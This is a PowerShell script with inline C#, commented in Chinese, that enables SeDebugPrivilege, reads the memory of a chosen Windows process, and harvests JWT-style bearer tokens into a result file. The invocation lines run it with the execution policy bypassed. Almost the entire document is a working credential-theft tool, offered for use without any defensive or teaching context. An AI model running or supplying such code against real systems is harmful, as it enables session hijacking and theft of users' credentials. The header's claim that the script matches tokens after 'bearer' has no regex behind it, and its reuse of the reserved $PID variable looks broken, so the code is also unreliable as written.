# Windows 提权 dump 进程内存搜明文 JWT
# 用法（管理员 PowerShell）:
#   powershell -ExecutionPolicy Bypass -File memdump_token.ps1 -ProcessName app
#   powershell -ExecutionPolicy Bypass -File memdump_token.ps1 -PID 1234 -Out result.txt
# 说明:
#   目标进程 High 完整性时，自身必须提权（RunAs管理员）并以 SeDebugPrivilege 读内存。
#   搜三类模式: JWT(eyJ...)、bearer 后跟token、自定义长token。

param(
    [string]$ProcessName = "",
    [int]$PID = 0,
    [string]$Out = ".\memdump_result.txt"
)

$ErrorActionPreference = 'SilentlyContinue'
$code = @'
using System;
using System.Runtime.InteropServices;
using System.Text;
using System.Collections.Generic;
public class MemDump {
 [DllImport("advapi32.dll", SetLastError=true)] public static extern bool OpenProcessToken(IntPtr h,uint a,out IntPtr t);
 [DllImport("advapi32.dll", SetLastError=true)] public static extern bool LookupPrivilegeValue(string s,string n,out long l);
 [DllImport("advapi32.dll", SetLastError=true)] public static extern bool AdjustTokenPrivileges(IntPtr t,bool d,ref TP tp,int l,IntPtr p,IntPtr r);
 [DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();
 [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a,bool i,int pid);
 [DllImport("kernel32.dll", SetLastError=true)] public static extern int VirtualQueryEx(IntPtr h,IntPtr addr,out MBI m,int len);
 [DllImport("kernel32.dll", SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h,IntPtr addr,byte[] buf,int len,out int rd);
 [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
 [StructLayout(LayoutKind.Sequential)] public struct TP { public int Count; public long Luid; public int Attr; }
 // x64: AllocationProtect(4) + padding(4) + RegionSize(8) —— 结构必须对齐!
 [StructLayout(LayoutKind.Sequential)] public struct MBI {
   public IntPtr BaseAddress; public IntPtr AllocationBase; public int AllocationProtect; public int Padding0;
   public IntPtr RegionSize; public int State; public int Protect; public int Type;
 }
 public static List<string> Find(int pid){
   var res = new List<string>();
   IntPtr tok; OpenProcessToken(GetCurrentProcess(),0x28,out tok);
   TP tp=new TP(); tp.Count=1; LookupPrivilegeValue(null,"SeDebugPrivilege",out tp.Luid); tp.Attr=2;
   AdjustTokenPrivileges(tok,false,ref tp,0,IntPtr.Zero,IntPtr.Zero);
   IntPtr h=OpenProcess(0x0410,false,pid);
   if(h==IntPtr.Zero){ res.Add("OPENFAIL "+Marshal.GetLastWin32Error()); return res; }
   long addr=0; long max=0x7ffffffffffL; var seen=new HashSet<string>();
   int regions=0, readok=0;
   var re = new System.Text.RegularExpressions.Regex(
     @"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}|[A-Za-z0-9_\-]{30,}\.[A-Za-z0-9_\-]{30,}\.[A-Za-z0-9_\-]{20,}");
   while(addr<max){
     MBI m; int r=VirtualQueryEx(h,new IntPtr(addr),out m,Marshal.SizeOf(typeof(MBI)));
     if(r==0){ break; }
     regions++; long size=(long)m.RegionSize;
     if(m.State==0x1000 && (m.Protect==1||m.Protect==4||m.Protect==2||m.Protect==8) && size>0 && size<100000000){
       byte[] buf=new byte[size]; int rd=0;
       if(ReadProcessMemory(h,new IntPtr(addr),buf,(int)size,out rd) && rd>0){
         readok++; string s=Encoding.ASCII.GetString(buf,0,rd);
         foreach(System.Text.RegularExpressions.Match mt in re.Matches(s)){
           if(!seen.Contains(mt.Value)){ seen.Add(mt.Value); res.Add("TOKEN::"+mt.Value); }
         }
       }
     }
     addr += size; if(size==0) addr+=4096;
   }
   res.Insert(0,"REGIONS="+regions+" READOK="+readok);
   CloseHandle(h); return res;
 }
}
'@
Add-Type $code -ErrorAction Stop

if ($PID -eq 0 -and $ProcessName -ne "") {
    $p = Get-Process $ProcessName -ErrorAction SilentlyContinue | Select-Object -First 1
    if (-not $p) { Write-Output "进程 $ProcessName 未找到"; exit }
    $PID = $p.Id
}
if ($PID -eq 0) { Write-Output "请指定 -ProcessName 或 -PID"; exit }

Write-Output "Dump PID=$PID"
$found = [MemDump]::Find($PID)
$found | ForEach-Object { Write-Output $_; Add-Content -Path $Out -Value $_ }
Write-Output "结果已保存: $Out"
